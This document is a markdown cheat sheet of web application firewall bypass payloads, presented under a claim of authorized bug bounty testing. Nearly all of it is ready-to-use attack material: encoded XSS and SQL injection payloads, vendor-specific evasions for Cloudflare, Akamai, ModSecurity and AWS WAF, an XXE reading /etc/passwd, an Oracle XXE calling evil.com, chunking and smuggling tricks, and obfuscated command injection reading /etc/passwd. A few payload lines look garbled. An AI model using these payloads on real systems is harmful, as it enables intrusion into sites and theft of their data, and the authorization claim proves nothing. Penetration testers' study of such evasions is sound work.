# WAF Bypass — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Generic Block Response** — 403/406 with WAF vendor signature in response
2. **Inconsistent Filtering** — Same payload blocked in one param but not another
3. **Encoding Gaps** — WAF decodes one layer but payload uses multiple encodings
4. **HTTP/2 Specific** — WAF inspects HTTP/1.1 but misses HTTP/2 features
5. **Content-Type Confusion** — WAF parses JSON but payload uses XML or multipart
6. **Chunked Transfer** — WAF fails to reassemble chunked encoding before inspection
7. **Request Smuggling** — WAF and backend disagree on request boundaries

## WAF Fingerprinting

```
# Trigger known signatures and check response
curl -s "https://target.com/?test=<script>alert(1)</script>" -o /dev/null -w "%{http_code}"

# Common WAF response signatures:
# Cloudflare: "Attention Required! | Cloudflare", cf-ray header
# Akamai: "Access Denied", AkamaiGHost header
# AWS WAF: 403 with "Request blocked"
# Imperva/Incapsula: "Request unsuccessful. Incapsula incident ID"
# ModSecurity: 403 with error page, or X-Mod-Security header
# Sucuri: "Access Denied - Sucuri Website Firewall"
# F5 BIG-IP ASM: "Request Rejected", TS cookie
# Barracuda: "Request blocked by Barracuda"
# Fortinet/FortiWeb: 403 with FortiWeb signature
```

## Universal Bypass Techniques

### Encoding Bypasses

**Double URL encoding:**
```
<script>alert(1)</script>
→ %253Cscript%253Ealert(1)%253C%252Fscript%253E
```

**Unicode encoding:**
```
alert → \\u0061\\u006c\\u0065\\u0072\\u0074
< → \\u003c
> → \\u003e
' → \\u0027
```

**HTML entity encoding:**
```
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">
```

**Hex encoding:**
```
<img src=x onerror=\x61\x6c\x65\x72\x74(1)>
' OR 1=1-- → \x27\x20\x4f\x52\x20\x31\x3d\x31\x2d\x2d
```

**Octal encoding:**
```
<img src=x onerror=\141\154\145\162\164(1)>
```

**Mixed encoding:**
```
%3Csvg%20onl%6Fad%3Dalert(1)%3E
<sv%67 o%6Elo%61d=ale%72t(1)>
```

### Whitespace and Comment Tricks

**Alternative whitespace:**
```
# Tab (%09), newline (%0a), carriage return (%0d), form feed (%0c)
<img%09src=x%09onerror=alert(1)>
<img%0asrc=x%0aonerror=alert(1)>
<img%0dsrc=x%0donerror=alert(1)>
<img/src=x/onerror=alert(1)>
```

**SQL comment injection:**
```
UN/**/ION SEL/**/ECT 1,2,3--
1'/*!50000UNION*//*!50000SELECT*/1,2,3--
1'/**/OR/**/1=1--
```

**JavaScript comment tricks:**
```
<script>al\
ert(1)</script>

<script>a]|[lert(1)</script>
<script>window['al'+'ert'](1)</script>
```

### Content-Type Manipulation

```
# WAF expects JSON, send as form
Content-Type: application/x-www-form-urlencoded
param=<script>alert(1)</script>

# WAF expects form, send as JSON
Content-Type: application/json
{"param":"<script>alert(1)</script>"}

# Multipart bypass
Content-Type: multipart/form-data; boundary=----abc
------abc
Content-Disposition: form-data; name="param"

<script>alert(1)</script>
------abc--

# XML content in JSON endpoint
Content-Type: text/xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>
```

### HTTP Method Manipulation

```
# WAF filters GET/POST but not others
PUT /vulnerable?param=<script>alert(1)</script>
PATCH /vulnerable?param=<script>alert(1)</script>

# X-HTTP-Method-Override
POST /api/endpoint
X-HTTP-Method-Override: PUT
X-Method-Override: PUT

# Method parameter
POST /api/endpoint?_method=PUT
```

### Request Size / Chunking

```
# Large request body — WAF may skip inspection above size limit
# Pad with junk before payload
POST /vulnerable
param=AAAA...(100KB)...AAAA<script>alert(1)</script>

# Chunked transfer encoding
Transfer-Encoding: chunked

5
<scri
3
pt>
9
alert(1)
a
</script>
0

```

### HTTP/2 and Protocol-Level

```
# HTTP/2 header injection
# HTTP/2 allows literal \r\n in header values
# WAF may not inspect pseudo-headers
:path: /vulnerable?param=<script>alert(1)</script>

# HTTP/2 CONTINUATION frame flood
# Split headers across many CONTINUATION frames
# Some WAFs only inspect initial HEADERS frame
```

## Vendor-Specific Bypasses

### Cloudflare WAF (from writeup - CVE-2023-50969 Imperva, applicable pattern)
```html
# Attribute breakout
<details/open/ontoggle=confirm(1)>
<svg/onload=prompt(1)>
<math><mtext><table><mglyph><svg><mtext><textarea><path id=x xmlns=http://www.w3.org/2000/svg>

# Encoding levels for CSPT
# Multiple levels of URL encoding bypass Cloudflare rules
%252e%252e%252f → ../ after double decode
```

### Akamai WAF
```html
<img src=x onerror="a]|[alert(1)">
<a/href="j%0aavascript:alert(1)">click
<svg/onload=eval(atob('YWxlcnQoMSk='))>
```

### ModSecurity / OWASP CRS
```html
# String concatenation
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=top[/al/.source+/ert/.source](1)>
<img src=x onerror=self[atob('YWxlcnQ=')](1)>

# SQL bypass
1' /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2,3--
```

### AWS WAF
```
# Request body size limit (8KB default)
# Payload after 8KB not inspected
POST /api param=AAA...(8KB)...AAAA' OR 1=1--

# URI path rules vs query string rules
# Different rule groups may have gaps
```

### Imperva SecureSphere (CVE-2023-50969)
```
# Protocol-level bypass
# Specific encoding patterns that SecureSphere's parser misses
# Multi-step encoding with charset tricks
```

## SQLi WAF Bypass Payloads

```sql
-- Comment variations
1'/**/OR/**/1=1--
1'%0aOR%0a1=1--

-- Function alternatives
SLEEP(5) → BENCHMARK(10000000,SHA1('test'))
CONCAT() → CONCAT_WS() → GROUP_CONCAT()

-- Case randomization
1' uNiOn SeLeCt 1,2,3--

-- Keyword splitting
1' UN%49ON SEL%45CT 1,2,3--

-- Scientific notation
1' OR 1e0=1e0--
1' OR 1.0=1.0--

-- XML functions (from writeup - Oracle/PostgreSQL)
1' AND extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % a SYSTEM "http://evil.com">%a;]>'),'/')--
1' AND XMLELEMENT(name a, 1)--

-- Hibernate HQL injection (from writeup)
ORDER BY (CASE WHEN (1=1) THEN name ELSE id END)
```

## XSS WAF Bypass Payloads

```html
<!-- Tag alternatives -->
<svg/onload=alert(1)>
<details/open/ontoggle=alert(1)>
<math><mtext><img src=x onerror=alert(1)>
<xss id=x tabindex=1 onfocus=alert(1)></xss>

<!-- Attribute alternatives -->
<body onpageshow=alert(1)>
<body onhashchange=alert(1)>
<input onfocus=alert(1) autofocus>

<!-- JavaScript alternatives -->
<script>window['al'+'ert'](1)</script>
<script>self[atob('YWxlcnQ=')](1)</script>
<script>[].constructor.constructor('alert(1)')()</script>
<script>Reflect.apply(alert,null,[1])</script>

<!-- Protocol alternatives -->
<a href="javascript:alert(1)">
<a href="data:text/html,<script>alert(1)</script>">
<a href="javascript&colon;alert(1)">
```

## Command Injection WAF Bypass

```bash
# Wildcard bypass
cat /etc/passwd → cat /etc/p?sswd → cat /etc/p*

# Variable substitution
cat /etc/passwd → c$()at /etc/passwd
whoami → w$()hoami → w`echo h`oami

# Newline bypass
;ls → %0als → $'\n'ls

# IFS bypass
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
{cat,/etc/passwd}

# Hex/octal bypass
$(printf '\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64')
```

## References
- Bypassing Imperva SecureSphere WAF (CVE-2023-50969) - HoyaHaxa
- Bypassing WAFs to Exploit CSPT Using Encoding Levels (Matan Berson)
- SQL Injection: Utilizing XML Functions to bypass WAFs
- ModSecurity CRS bypass techniques
- HTTP/2 WAF bypass via CONTINUATION frames
